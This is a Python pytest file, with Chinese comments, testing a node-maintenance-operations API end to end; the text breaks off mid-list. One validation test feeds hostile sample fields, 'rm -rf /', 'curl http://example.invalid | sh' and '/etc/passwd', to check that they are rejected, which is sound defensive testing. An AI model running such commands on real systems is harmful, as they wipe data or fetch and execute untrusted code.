"""B7：节点维护操作与进度事件端到端（真实 PG + 真实 HTTP）。

覆盖契约 §9.13.1 五条端点与架构 A.1.6.1 持久层：

1. `POST /nodes/{id}/operations` 登记（201、只登记不派发、幂等、异内容 409、未知节点 404）；
2. `GET /nodes/{id}/operations` 列表（分页、`size ≤ 100`、`created_at DESC, id DESC` 稳定序）；
3. `GET /nodes/{id}/operations/{operation_id}` 详情（`steps[]` 由事件派生、路径不匹配 404）；
4. `GET .../events` 事件分页（`after_seq` / `limit ≤ 100` / `next_after_seq`）；
5. `POST .../events` 补报（202、同 event_id 幂等、异内容 409、字段非法 400、>16KiB 400）。

以及两条设计约束的实测：**进度补报不推进节点心跳/采样**；**未结操作占单节点互斥**。

说明：`dfc/web/routes.py` / `ext/__init__.py` 已自动汇总本域 `ROUTES`，这里仍沿用
`test_node_api.py` 的做法把本域 `ROUTES` 幂等插到 `/api/v1/.*` 兜底之前，保证真实
HTTP 打到真实 handler（并行开发期间路由文件可能被别的 agent 改动）。
"""

from __future__ import annotations

import json
import os
import uuid
import zlib
from datetime import timedelta
from typing import Any
from urllib.parse import urlencode

import psycopg
import pytest
import support

from dfc.common import timeutil
from dfc.runtime.worker import reservation as reservation_service
import functools
from rt_ports import PORTS

_reserve_stage = functools.partial(reservation_service.reserve_stage, ports=PORTS)
from dfc.services.node import bootstrap, coordinator, heartbeat
from dfc.store.pg import Database
from dfc.web.handlers import node as node_handlers
from dfc.web.handlers.ext import node_operations as node_operations_handlers
from dfc.web.handlers.ext import node_ops as node_ops_handlers

DOMAIN_ROUTES = (
    list(node_handlers.ROUTES)
    + list(node_ops_handlers.ROUTES)
    + list(node_operations_handlers.ROUTES)
)

#: 直插 install 行时用的**占位**制品信息（0043 起 install 必须同时有
#: `install_dir` / `artifact_version` / `artifact_sha256`，`ck_node_operation_artifact`
#: 只要求非空，不校验内容；`upgrade` 已在迁移 0054 的 kind 闭集里取消）。
#: 走 API 的用例由 `bootstrap.plan` 派生真实摘要，不用这两个值。
NATS_ARTIFACT_VERSION = "2.12.14"
ARTIFACT_SHA256 = "a" * 64

#: 直插 install 行时用的**占位**策略摘要（0044 的 `ck_node_operation_install_policy`
#: 要求 install 的 `install_policy_sha256` 非空）。走 API 的用例由受理时的策略摘要
#: 覆盖，不用这个值。
POLICY_SHA256 = "b" * 64

#: 管理员允许的根（部署键 `DFC_NODE_INSTALL_ROOTS_LINUX` / `..._WINDOWS` 的值）。
#: 允许根不是代码常量，默认空数组 = 不允许 install（见 test_node_install_policy.py；
#: `upgrade` 已在迁移 0054 的 kind 闭集里取消）。
ROOTS_LINUX = ["/opt/dfc", "/srv/dfc", "/usr/local/dfc", "/data/dfc"]
ROOTS_WINDOWS = ["C:\\DFC", "C:\\Program Files\\DFC"]

#: 直插节点行时写的安装目录（迁移 0056 的 `dfc_node.install_dir`）。契约 `:1217` 起，
#: 安装归属在**登记**时固定，维护操作不再接受调用方路径（`:1694`），所以 install 受理读到
#: 的就是这个登记值。取 `ROOTS_LINUX` 里的一个根，且不落在 `PROTECTED_PATHS` 上。
REGISTERED_DIR = "/opt/dfc/nats"

#: 每个节点的受保护目录（部署键 `DFC_NODE_PROTECTED_PATHS` 的一个值）。
PROTECTED_PATHS = [
    "/var/lib/dfc",
    "/var/backups/dfc",
    "/etc/dfc",
    "C:\\ProgramData\\DFC",
    "C:\\Windows",
]

#: `POST /nodes/{id}/operations` 的 201 响应体字段（契约 §9.13.1 第 1 行逐字）
SUMMARY_KEYS = {
    "operation_id",
    "node_id",
    "kind",
    "state",
    "revision",
    "created_at",
    "events_url",
}

#: 详情响应体字段（契约 §9.13.1 第 3 行）
DETAIL_KEYS = {
    "operation_id",
    "node_id",
    "kind",
    "state",
    "revision",
    "created_at",
    "updated_at",
    "steps",
    "last_received_at",
}

#: `steps[]` 每项字段（契约 §9.13.1 第 3 行）
STEP_KEYS = {
    "step_id",
    "component",
    "action",
    "status",
    "started_at",
    "finished_at",
    "result",
    "safe_error_code",
    "safe_error_message",
}


# --------------------------------------------------------------------------- #
# 部署键（受控配置）
# --------------------------------------------------------------------------- #
def _install_policy(monkeypatch) -> None:
    """把三个安装目录策略部署键设成一套可用的值（每个用例单独生效、跑完自动还原）。"""
    monkeypatch.setenv("DFC_NODE_INSTALL_ROOTS_LINUX", json.dumps(ROOTS_LINUX))
    monkeypatch.setenv("DFC_NODE_INSTALL_ROOTS_WINDOWS", json.dumps(ROOTS_WINDOWS))
    monkeypatch.setenv("DFC_NODE_PROTECTED_PATHS", "{}")


def _bind_policy(node_id: str) -> None:
    """把该节点写进受保护目录清单（清单按 node_id 索引，node_id 运行时才有）。"""
    raw = os.environ.get("DFC_NODE_PROTECTED_PATHS") or "{}"
    data = json.loads(raw)
    data[node_id] = list(PROTECTED_PATHS)
    os.environ["DFC_NODE_PROTECTED_PATHS"] = json.dumps(data)


# --------------------------------------------------------------------------- #
# 路由挂载 / 运行器
# --------------------------------------------------------------------------- #
def _mount_routes(monkeypatch) -> None:
    """保证本域路由已挂到 `/api/v1/.*` 兜底之前（`routes.py` 已收集时幂等）。"""
    import dfc.app as app_module

    patterns = {pattern for pattern, _ in app_module.ROUTES}
    merged = [(pattern, handler) for pattern, handler in DOMAIN_ROUTES if pattern not in patterns]
    merged.extend(app_module.ROUTES)
    monkeypatch.setattr(app_module, "ROUTES", merged, raising=False)


def _run(api_db: str, monkeypatch, scenario) -> None:
    _mount_routes(monkeypatch)
    _install_policy(monkeypatch)

    async def _main() -> None:
        async with support.running_api(api_db) as api:
            await scenario(api, api_db)

    support.run(_main)


# --------------------------------------------------------------------------- #
# 种数据 / 读回
# --------------------------------------------------------------------------- #
async def _execute(dsn: str, sql: str, params: tuple = ()) -> None:
    db = Database(dsn, name="dfc-test-op-seed", min_size=1, max_size=2)
    await db.open()
    try:
        await db.execute(sql, params)
    finally:
        await db.close()


async def _fetch_all(dsn: str, sql: str, params: tuple = ()) -> list[dict[str, Any]]:
    db = Database(dsn, name="dfc-test-op-read", min_size=1, max_size=2)
    await db.open()
    try:
        return await db.fetch_all(sql, params)
    finally:
        await db.close()


async def _fetch_one(dsn: str, sql: str, params: tuple = ()) -> dict[str, Any] | None:
    db = Database(dsn, name="dfc-test-op-read1", min_size=1, max_size=2)
    await db.open()
    try:
        return await db.fetch_one(sql, params)
    finally:
        await db.close()


def _seeded_ip(node_id: str) -> str:
    """由 node_id 稳定派生测试节点 IP（`uq_node_ip` 要求同库内唯一）。

    不用内置 `hash()`：它带进程级随机盐，同一测试里两个 node_id 可能碰巧落到
    同一个地址，让 `INSERT INTO dfc_node` 撞唯一约束而出现「看心情红」的假失败。
    `zlib.crc32` 稳定，且取两段八位组把碰撞概率压到可忽略。
    """
    digest = zlib.crc32(node_id.encode("utf-8"))
    return f"10.9.{(digest >> 8) % 20}.{digest % 250 + 1}"


async def _seed_node(
    dsn: str,
    node_id: str,
    *,
    status: str = "online",
    heartbeat_at: Any = None,
    sampled_at: Any = None,
    os_name: str | None = "linux",
    arch: str | None = "amd64",
) -> str:
    """直插一台节点。

    同时写入登记期固定的安装目录（`REGISTERED_DIR`）：契约 `:1217` 要求 `POST /nodes`
    登记时带 `install_dir`，`:1694` 又禁止维护操作再带路径，install 受理只能读这个列。

    `os` / `arch` 默认写 `linux` / `amd64`：install 受理要在受理时冻结
    制品版本与摘要，而制品按平台派生（`bootstrap.plan`），平台未登记的节点会被失败关闭
    （`node.platform_unset`）。需要「平台未登记」的用例显式传 `os_name=None, arch=None`。
    """
    await _execute(
        dsn,
        # 0060 约束 B：活跃节点行必须同时有安装目录与两列凭据密文；本用例不触发解密，占位形似即可。
        "INSERT INTO dfc_node (id, name, ip, status, quota, running, version,"
        " heartbeat_at, sampled_at, registered_at, os, arch, install_dir,"
        " os_username_cipher, os_password_cipher)"
        " VALUES (%s, %s, %s, %s, 1, 0, %s, %s, %s, %s, %s, %s, %s, 'v1:k1:AAAAAAAAAAAAAAAA:BBBBBBBBBBBBBBBB',"
        " 'v1:k1:CCCCCCCCCCCCCCCC:DDDDDDDDDDDDDDDD')",
        (
            node_id,
            f"节点 {node_id}",
            _seeded_ip(node_id),
            status,
            "1.0.0",
            heartbeat_at,
            sampled_at,
            timeutil.now(),
            os_name,
            arch,
            REGISTERED_DIR,
        ),
    )
    _bind_policy(node_id)
    return node_id


async def _super_user_id(dsn: str) -> str:
    row = await _fetch_one(dsn, "SELECT id FROM dfc_user WHERE role = 'super' LIMIT 1")
    assert row is not None, "引导超管未创建"
    return str(row["id"])


async def _seed_operation(
    dsn: str,
    node_id: str,
    operation_id: str,
    *,
    kind: str = "install",
    state: str = "succeeded",
    created_at: Any = None,
    install_dir: str = "/opt/dfc/nats",
) -> str:
    """直接写一条**已结**操作（列表/排序用例需要多条，API 只允许一条未结）。

    设计口径：
    - 迁移 0054（契约 `:1694`）已把 `kind` 闭集收敛为 install/stop/uninstall/drain/resume，
      **产品操作集合不含 upgrade**，所以这里不再产出 upgrade 行；
    - 迁移 0052 删除 `credential_revision`（新设计不再按凭据修订冻结），
      只保留非秘密的 `host_identity`（契约 `:1694`、0052 的 `ck_node_operation_os_baseline`）；
    - 0043 起 install 要冻结安装目录与制品摘要（`ck_node_operation_install_dir` /
      `ck_node_operation_artifact`），0044 起还要 `install_policy_sha256`
      （`ck_node_operation_install_policy`），其余 kind 这些列必须留空。
    """
    created = created_at or timeutil.utcnow()
    # `ck_node_operation_finished`：终态必须带 finished_at，非终态必须为 NULL
    finished = created if state in ("succeeded", "failed") else None
    os_op = kind == "install"
    await _execute(
        dsn,
        "INSERT INTO dfc_node_operation"
        " (id, node_id, kind, state, created_by, revision, created_at, finished_at,"
        " expected_control_revision, host_identity,"
        " install_dir, artifact_version, artifact_sha256, install_policy_sha256)"
        " VALUES (%s, %s, %s, %s, %s, 1, %s, %s, 1, '{}'::jsonb, %s, %s, %s, %s)",
        (
            operation_id,
            node_id,
            kind,
            state,
            await _super_user_id(dsn),
            created,
            finished,
            install_dir if os_op else None,
            NATS_ARTIFACT_VERSION if os_op else None,
            ARTIFACT_SHA256 if os_op else None,
            POLICY_SHA256 if os_op else None,
        ),
    )
    return operation_id


async def _seed_installation(dsn: str, node_id: str, *, install_dir: str = "/opt/dfc/nats") -> str:
    """直插一条非秘密安装归属记录（0043 的 `dfc_node_installation`）。

    安装归属由 `POST /nodes` 登记时固定（契约 `:1217`，迁移 0056 的
    `dfc_node.install_dir`），维护操作沿用这份归属、不再接受调用方路径（`:1694`）；
    `upgrade` 已在迁移 0054 的 kind 闭集里取消，本 helper 只服务 install 受理。
    记录里只有节点、目录、实例与可移除内容，不含任何口令/密文/主机身份秘密。
    """
    await _execute(
        dsn,
        "INSERT INTO dfc_node_installation"
        " (node_id, install_dir, instance_id, artifact_version, protected_paths,"
        " created_at, updated_at)"
        " VALUES (%s, %s, %s, %s, '[]'::jsonb, now(), now())"
        " ON CONFLICT (node_id) DO UPDATE SET install_dir = EXCLUDED.install_dir",
        (node_id, install_dir, str(uuid.uuid4()), NATS_ARTIFACT_VERSION),
    )
    return install_dir


def _key() -> str:
    """幂等键必须是 UUIDv4（`idempotency.extract_key` 的硬约束）。"""
    return str(uuid.uuid4())


def _op_id() -> str:
    return str(uuid.uuid4())


def _event_id() -> str:
    return str(uuid.uuid4())


async def _register(
    api,
    token: str,
    node_id: str,
    *,
    operation_id: str | None = None,
    kind: str = "install",
    components: list[str] | None = None,
    note: str | None = None,
    expected_control_revision: Any = 1,
    key: str | None = None,
) -> Any:
    body: dict[str, Any] = {
        "operation_id": operation_id or _op_id(),
        "kind": kind,
        "components": components if components is not None else ["worker", "nats"],
        "expected_control_revision": expected_control_revision,
    }
    # 契约 `:1694`：operations 请求体**不接受** install_dir / username / password / 命令 /
    # 脚本 / 任意路径——安装归属在 `POST /nodes` 登记时固定（`:1217`），install 沿用登记目录。
    # 本 helper 因此从不带 `install_dir`；「带了要被 400」由专门用例覆盖。
    if note is not None:
        body["note"] = note
    return await api.post(
        f"/nodes/{node_id}/operations",
        token=token,
        body=body,
        headers={"Idempotency-Key": key or _key()},
    )


async def _post_event(
    api,
    token: str,
    node_id: str,
    operation_id: str,
    body: dict[str, Any],
    *,
    key: str | None = None,
) -> Any:
    return await api.post(
        f"/nodes/{node_id}/operations/{operation_id}/events",
        token=token,
        body=body,
        headers={"Idempotency-Key": key or _key()},
    )


def _event_body(
    *,
    event_id: str | None = None,
    status: str = "running",
    step_id: str | None = "worker",
    occurred_at: str | None = None,
    **extra: Any,
) -> dict[str, Any]:
    body: dict[str, Any] = {
        "event_id": event_id or _event_id(),
        "status": status,
        "occurred_at": occurred_at or timeutil.fmt(timeutil.utcnow()),
    }
    if step_id is not None:
        body["step_id"] = step_id
    body.update(extra)
    return body


#: 控制操作（drain/resume）响应体字段 = 摘要 7 键 + 契约「控制项另含」5 键（§9.13.1）
CONTROL_KEYS = SUMMARY_KEYS | {
    "control_revision",
    "scheduling_disabled",
    "drain_operation_id",
    "safe_to_stop",
    "blocked_reasons",
}


async def _post_control(
    api,
    token: str,
    node_id: str,
    *,
    kind: str,
    expected: Any,
    drain_operation_id: str | None = None,
    operation_id: str | None = None,
    components: list[str] | None = None,
    note: str | None = None,
    key: str | None = None,
) -> Any:
    """`POST /nodes/{id}/operations` 控制类提交（drain/resume 必带控制基线）。"""
    body: dict[str, Any] = {
        "operation_id": operation_id or _op_id(),
        "kind": kind,
        "components": components if components is not None else ["worker", "nats"],
        "expected_control_revision": expected,
    }
    if drain_operation_id is not None:
        body["drain_operation_id"] = drain_operation_id
    if note is not None:
        body["note"] = note
    return await api.post(
        f"/nodes/{node_id}/operations",
        token=token,
        body=body,
        headers={"Idempotency-Key": key or _key()},
    )


async def _drain(api, token: str, node_id: str, *, expected: Any, **extra: Any) -> Any:
    return await _post_control(api, token, node_id, kind="drain", expected=expected, **extra)


async def _resume(
    api,
    token: str,
    node_id: str,
    *,
    expected: Any,
    drain_operation_id: str,
    **extra: Any,
) -> Any:
    return await _post_control(
        api,
        token,
        node_id,
        kind="resume",
        expected=expected,
        drain_operation_id=drain_operation_id,
        **extra,
    )


async def _node_row(dsn: str, node_id: str) -> dict[str, Any]:
    row = await _fetch_one(dsn, "SELECT * FROM dfc_node WHERE id = %s", (node_id,))
    assert row is not None, f"节点 {node_id} 不存在"
    return row


async def _seed_execution(dsn: str, execution_id: str, *, owner: str = "alice") -> str:
    await _execute(
        dsn,
        "INSERT INTO dfc_execution (id, flow_id, release, run_id, status, trigger_kind,"
        " trace_id, started_at, created_by, flow_owner, workspace_id)"
        " VALUES (%s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s)",
        (
            execution_id,
            "flow_a",
            "r1",
            f"run_{execution_id}",
            "running",
            "manual",
            "t" * 32,
            timeutil.utcnow(),
            owner,
            owner,
            support.TEST_WORKSPACE_ID,
        ),
    )
    return execution_id


async def _seed_lease(
    dsn: str,
    *,
    node_id: str,
    execution_id: str,
    reservation_id: str,
    step_id: str = "worker",
    status: str = "leased",
) -> None:
    """在节点上种「活动预留 + 已授予租约」的真实行——排空必须看得见它们。"""
    await _seed_execution(dsn, execution_id)
    await _execute(
        dsn,
        "INSERT INTO dfc_stage_node_reservation (id, execution_id, stage_id, node_id,"
        " placement_revision, generation, slots, cpu_units, memory_bytes, state)"
        " VALUES (%s, %s, %s, %s, 1, 1, 1, 1, 268435456, 'active')",
        (reservation_id, execution_id, "stage_1", node_id),
    )
    await _execute(
        dsn,
        "INSERT INTO dfc_exec_step (execution_id, step_id, name, status, worker,"
        " reservation_id, lease_id, owner_instance_id)"
        " VALUES (%s, %s, %s, %s, %s, %s, %s, %s)",
        (
            execution_id,
            step_id,
            f"步骤 {step_id}",
            status,
            "node-op",
            reservation_id,
            f"lease-{step_id}",
            "inst-1",
        ),
    )


# --------------------------------------------------------------------------- #
# 1. 登记
# --------------------------------------------------------------------------- #
def test_register_operation_records_only(api_db, monkeypatch):
    """201 只登记与审计：不派发命令、不动节点心跳/采样/配额。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-1", heartbeat_at=None, sampled_at=None)

        resp = await _register(api, token, "node-op-1", note="首次部署")
        assert resp.status == 201, resp.raw
        data = resp.data
        assert set(data) == SUMMARY_KEYS, data
        assert data["node_id"] == "node-op-1"
        assert data["kind"] == "install"
        # 契约：登记后状态是 awaiting_report（等本机回报，不推断开始/成功）
        assert data["state"] == "awaiting_report"
        assert data["revision"] == 1
        assert data["created_at"], data
        assert data["events_url"] == (
            f"/api/v1/nodes/node-op-1/operations/{data['operation_id']}/events"
        )

        rows = await _fetch_all(
            dsn, "SELECT * FROM dfc_node_operation WHERE id = %s", (data["operation_id"],)
        )
        assert len(rows) == 1
        row = rows[0]
        # 只登记：时间线除 created_at 外全空，没有命令/结果字段被写入
        assert row["state"] == "awaiting_report"
        assert row["started_at"] is None
        assert row["last_received_at"] is None
        assert row["finished_at"] is None
        assert row["created_by"] is not None
        assert row["created_at"] == data["created_at"] or row["created_at"] is not None

        events = await _fetch_all(
            dsn, "SELECT * FROM dfc_node_operation_event WHERE operation_id = %s",
            (data["operation_id"],),
        )
        assert events == [], "登记操作不应产生任何事件"

        # 「不推进节点心跳、采样」：节点行原样
        node = await _fetch_one(dsn, "SELECT * FROM dfc_node WHERE id = 'node-op-1'")
        assert node is not None
        assert node["heartbeat_at"] is None
        assert node["sampled_at"] is None
        assert int(node["quota"]) == 1
        assert int(node["running"]) == 0

        audits = await _fetch_all(
            dsn, "SELECT * FROM dfc_audit WHERE action = %s", ("登记节点维护操作",)
        )
        assert len(audits) == 1, audits

    _run(api_db, monkeypatch, scenario)


def test_register_same_id_same_content_returns_original(api_db, monkeypatch):
    """同 operation_id 同内容 → 返回原记录（created_at / revision 不变）。

    刻意用**不同的 Idempotency-Key**：这样命中的是服务层的「原记录」语义，
    而不是幂等层重放（两者都要成立，分别覆盖）。
    """

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-2")
        operation_id = _op_id()

        key = _key()
        first = await _register(api, token, "node-op-2", operation_id=operation_id, key=key)
        assert first.status == 201, first.raw

        # 换一个 Idempotency-Key 重发同内容：命中服务层「同操作号同内容返回原记录」
        second = await _register(api, token, "node-op-2", operation_id=operation_id)
        assert second.status == 201, second.raw
        assert second.data == first.data, (second.data, first.data)

        # 同 key 重放同内容：命中幂等层重放，同样回 201 与同一响应体
        replay = await _register(api, token, "node-op-2", operation_id=operation_id, key=key)
        assert replay.status == 201, replay.raw
        assert replay.data == first.data, (replay.data, first.data)

        rows = await _fetch_all(dsn, "SELECT count(*) AS c FROM dfc_node_operation")
        assert int(rows[0]["c"]) == 1

    _run(api_db, monkeypatch, scenario)


def test_register_same_id_different_content_conflict(api_db, monkeypatch):
    """同 operation_id 异内容 → 409 `node.operation_conflict`。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-3")
        operation_id = _op_id()

        ok = await _register(api, token, "node-op-3", operation_id=operation_id, kind="install")
        assert ok.status == 201, ok.raw

        clash = await _register(api, token, "node-op-3", operation_id=operation_id, kind="uninstall")
        assert clash.status == 409, clash.raw
        assert clash.err == "node.operation_conflict", clash.raw

        # 同一个 operation_id 挂到另一个节点也属于「异内容」
        await _seed_node(dsn, "node-op-3b")
        other = await _register(api, token, "node-op-3b", operation_id=operation_id)
        assert other.status == 409, other.raw
        assert other.err == "node.operation_conflict", other.raw

        # components 是登记内容的一部分（0026 已落库）：仅 components 不同也算异内容，
        # 不能当重放。否则「装 worker」会被误认成「装 nats」的重放而静默忽略。
        bad_components = await _register(
            api, token, "node-op-3", operation_id=operation_id, components=["worker"]
        )
        assert bad_components.status == 409, bad_components.raw
        assert bad_components.err == "node.operation_conflict", bad_components.raw

        # 仅 note 不同同样是异内容（note 也落库了，判等必须覆盖）
        bad_note = await _register(
            api, token, "node-op-3", operation_id=operation_id,
            components=["worker", "nats"], note="换个说法",
        )
        assert bad_note.status == 409, bad_note.raw
        assert bad_note.err == "node.operation_conflict", bad_note.raw

        # components 顺序不同但集合相同：规范化后视为同内容（去重小写，不比顺序）
        reordered = await _register(
            api, token, "node-op-3", operation_id=operation_id, components=["nats", "worker"]
        )
        assert reordered.status == 201, reordered.raw
        assert reordered.data == ok.data, (reordered.data, ok.data)

    _run(api_db, monkeypatch, scenario)


def test_event_payload_fields_land_and_surface(api_db, monkeypatch):
    """0026：component / action / 本机时间 / 成果摘要真的落库，并如实回给 events[] 与 steps[]。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-11")
        created = await _register(api, token, "node-op-11")
        assert created.status == 201, created.raw
        operation_id = created.data["operation_id"]

        event_id = _event_id()
        resp = await _post_event(
            api, token, "node-op-11", operation_id,
            _event_body(
                event_id=event_id,
                step_id="worker-install",
                status="running",
                component="worker",
                action="install",
                started_at="2026-05-01 10:00:00",
                result="开始安装 worker",
            ),
        )
        assert resp.status == 202, resp.raw

        # 落库事实（不是只在响应里编造）：事件行真的有这些列值
        row = await _fetch_one(
            dsn,
            "SELECT component, action, started_at, finished_at, result_summary"
            " FROM dfc_node_operation_event WHERE operation_id = %s AND id = %s",
            (operation_id, event_id),
        )
        assert row is not None, "事件行未落库"
        assert row["component"] == "worker", row
        assert row["action"] == "install", row
        assert timeutil.fmt(row["started_at"]) == "2026-05-01 10:00:00", row
        assert row["finished_at"] is None, row
        assert row["result_summary"] == "开始安装 worker", row

        events = await api.get(
            f"/nodes/node-op-11/operations/{operation_id}/events?limit=10", token=token
        )
        assert events.status == 200, events.raw
        item = events.data["items"][0]
        assert item["event_id"] == event_id, item
        assert item["component"] == "worker", item
        assert item["action"] == "install", item
        assert item["started_at"] == "2026-05-01 10:00:00", item
        assert item["finished_at"] is None, item
        assert item["result"] == "开始安装 worker", item

        detail = await api.get(
            f"/nodes/node-op-11/operations/{operation_id}", token=token
        )
        assert detail.status == 200, detail.raw
        step = detail.data["steps"][0]
        assert set(step) == STEP_KEYS, step
        assert step["step_id"] == "worker-install"
        assert step["component"] == "worker", step
        assert step["action"] == "install", step
        assert step["started_at"] == "2026-05-01 10:00:00", step
        assert step["finished_at"] is None, step
        assert step["result"] == "开始安装 worker", step

        # 后续事件不带 component/action 时，不清空该步骤已知的 component/action
        follow = await _post_event(
            api, token, "node-op-11", operation_id,
            _event_body(step_id="worker-install", status="succeeded", finished_at="2026-05-01 10:05:00"),
        )
        assert follow.status == 202, follow.raw
        after = await api.get(f"/nodes/node-op-11/operations/{operation_id}", token=token)
        step = after.data["steps"][0]
        assert step["status"] == "succeeded", step
        assert step["component"] == "worker", step
        assert step["action"] == "install", step
        assert step["started_at"] == "2026-05-01 10:00:00", step
        # 终态用事件自带的**本机** finished_at，而不是服务器 received_at
        assert step["finished_at"] == "2026-05-01 10:05:00", step
        assert step["result"] == "开始安装 worker", step

    _run(api_db, monkeypatch, scenario)


def test_register_unknown_node_not_found(api_db, monkeypatch):
    """未知节点 → 404 `node.not_found`（五条端点都要先认节点）。"""

    async def scenario(api, dsn):
        token = await api.ready_token()

        created = await _register(api, token, "node-ghost")
        assert created.status == 404, created.raw
        assert created.err == "node.not_found", created.raw

        listed = await api.get("/nodes/node-ghost/operations", token=token)
        assert listed.status == 404, listed.raw
        assert listed.err == "node.not_found", listed.raw

        detail = await api.get(f"/nodes/node-ghost/operations/{_op_id()}", token=token)
        assert detail.status == 404, detail.raw
        assert detail.err == "node.not_found", detail.raw

        events = await api.get(f"/nodes/node-ghost/operations/{_op_id()}/events", token=token)
        assert events.status == 404, events.raw
        assert events.err == "node.not_found", events.raw

    _run(api_db, monkeypatch, scenario)


def test_register_rejects_path_and_credential_fields(api_db, monkeypatch):
    """请求体带 install_dir / username / password / 任意路径 → 400 `node.operation_invalid`。

    依据：契约 `:1694`（§9.13.1）——operations 只接受
    `{operation_id, kind, components, note?, expected_control_revision, drain_operation_id?}`，
    「不接受 install_dir / username / password / 命令 / 脚本 / 任意路径」；安装归属在
    `POST /nodes` 登记时固定（`:1217`），install 一律沿用登记的目录。
    """

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-path")

        base = {
            "operation_id": _op_id(),
            "kind": "install",
            "components": ["worker", "nats"],
            "expected_control_revision": 1,
        }
        extra_fields = [
            {"install_dir": "/srv/evil/nats"},
            {"username": "root"},
            {"password": "Secret!2026"},
            {"command": "rm -rf /"},
            {"script": "curl http://example.invalid | sh"},
            {"path": "/etc/passwd"},
        ]
        for extra in extra_fields:
            body = dict(base, operation_id=_op_id(), **extra)
            resp = await api.post(
                "/nodes/node-op-path/operations",
                token=token,
                body=body,
                headers={"Idempotency-Key": _key()},
            )
            assert resp.status == 400, (extra, resp.raw)
            assert resp.err == "node.operation_invalid", (extra, resp.raw)

        rows = await _fetch_all(
            dsn, "SELECT id FROM dfc_node_operation WHERE node_id = %s", ("node-op-path",)
        )
        assert rows == [], rows

        # 对照：不带这些字段的合法 install 仍然受理（201 awaiting_report）
        ok = await _register(api, token, "node-op-path", kind="install")
        assert ok.status == 201, ok.raw

    _run(api_db, monkeypatch, scenario)


def test_register_install_rejects_unclosed_platform(api_db, monkeypatch):
    """平台在源码包矩阵里但安装链未闭合（Windows amd64）→ 400 `node.platform_unsupported`。

    依据：契约 `:1316`——`supported=false` 表示登记平台尚无完整受支持制品或运行前置条件，
    「此时不得受理安装」，且 Windows 在 WinRM HTTPS 与包内 WinSW 生命周期入口完成实现与
    验收前必须为 `supported=false`；`:1318` 明写「安装仅在 `available=true` 且
    `supported=true` 时受理」，错误列为 400 `node.platform_unsupported`。`bootstrap.plan` 只对两类抛错：未登记
    os/arch（409 `node.platform_unset`）与矩阵外平台（400 `node.platform_unsupported`）；
    矩阵内未闭合的平台（`bootstrap.UNCLOSED_PLATFORMS`，目前是 Windows amd64）它只回
    `supported=false`，所以 install 受理必须自己判——否则会受理一个 `connect_verify`
    必然撞 `os.transport_unavailable` 的平台，操作卡在未结态并占掉单节点互斥。

    注意 `deploy/nats/SHA256SUMS` 里**有** windows-amd64 的官方摘要，
    `_frozen_artifact` 原有的「制品缺失 / 摘要为空」检查拦不住它（见反证记录）。
    """

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-win", os_name="windows", arch="amd64")
        before = await _fetch_one(
            dsn,
            "SELECT status, control_revision, scheduling_disabled "
            "FROM dfc_node WHERE id = %s",
            ("node-op-win",),
        )
        assert before is not None

        resp = await _register(api, token, "node-op-win", kind="install")
        assert resp.status == 400, resp.raw
        assert resp.err == "node.platform_unsupported", resp.raw
        # 文案要能行动：带 `bootstrap.plan` 给出的平台原因与具体 os/arch
        reason = bootstrap.UNCLOSED_PLATFORMS[("windows", "amd64")]
        assert reason in resp.message, resp.message
        assert "windows / amd64" in resp.message, resp.message
        assert resp.data["reason"] == reason, resp.data
        assert resp.data["platform"] == {
            "os": "windows",
            "arch": "amd64",
            "supported": False,
        }, resp.data

        # 不受理 = 什么都不落：没有操作行，节点状态/控制修订/调度禁用一个都不动
        rows = await _fetch_all(
            dsn,
            "SELECT id FROM dfc_node_operation WHERE node_id = %s",
            ("node-op-win",),
        )
        assert rows == [], rows
        after = await _fetch_one(
            dsn,
            "SELECT status, control_revision, scheduling_disabled "
            "FROM dfc_node WHERE id = %s",
            ("node-op-win",),
        )
        assert after == before, (before, after)

        # 对照：Linux amd64 仍照常受理（修复不能一刀切），且制品与摘要来自真实矩阵
        await _seed_node(dsn, "node-op-lin")
        ok = await _register(api, token, "node-op-lin", kind="install")
        assert ok.status == 201, ok.raw
        assert ok.data["state"] == "awaiting_report", ok.data
        frozen = await _fetch_one(
            dsn,
            "SELECT artifact_version, artifact_sha256 FROM dfc_node_operation WHERE id = %s",
            (ok.data["operation_id"],),
        )
        assert frozen is not None, frozen
        assert frozen["artifact_version"] == bootstrap.NATS_VERSION, frozen
        assert len(frozen["artifact_sha256"]) == 64, frozen

    _run(api_db, monkeypatch, scenario)


def test_register_second_unfinished_operation_conflicts(api_db, monkeypatch):
    """单节点互斥：同节点已有未结操作且 operation_id 不同 → 409（实现取舍，见报告）。

    依据：A.1.6.1「未结或未知操作继续占单节点互斥，不按到期自动清理」+ 迁移 0025 的
    `uq_node_active_operation`。契约 §9.13.1 的失败列没写这一种，本实现保留互斥语义。
    """

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-4")

        first = await _register(api, token, "node-op-4")
        assert first.status == 201, first.raw

        second = await _register(api, token, "node-op-4", kind="uninstall")
        assert second.status == 409, second.raw
        assert second.err == "node.operation_conflict", second.raw

        # 已结操作不占互斥位：先补一条终态事件结清，再登记新操作即可
        done = await _post_event(
            api, token, "node-op-4", first.data["operation_id"],
            _event_body(status="succeeded", step_id=None),
        )
        assert done.status == 202, done.raw
        assert done.data["state"] == "succeeded", done.data

        # 换 install 看「已结操作不占互斥位」；uninstall/stop 的受理码是 202（见 CREATED_STATUS）
        third = await _register(api, token, "node-op-4", kind="install")
        assert third.status == 201, third.raw
        assert third.data["state"] == "awaiting_report"

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 2. 列表
# --------------------------------------------------------------------------- #
def test_list_operations_paging_and_stable_order(api_db, monkeypatch):
    """`{items,total,page,size}`、`size ≤ 100`、`created_at DESC, id DESC`。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-5")
        base = timeutil.utcnow()
        seeded = [
            ("op-old-1", "install", base - timedelta(minutes=5)),
            ("op-old-2", "uninstall", base - timedelta(minutes=4)),
            ("op-old-3", "install", base - timedelta(minutes=3)),
            ("op-old-4", "install", base - timedelta(minutes=2)),
            ("op-old-5", "install", base - timedelta(minutes=1)),
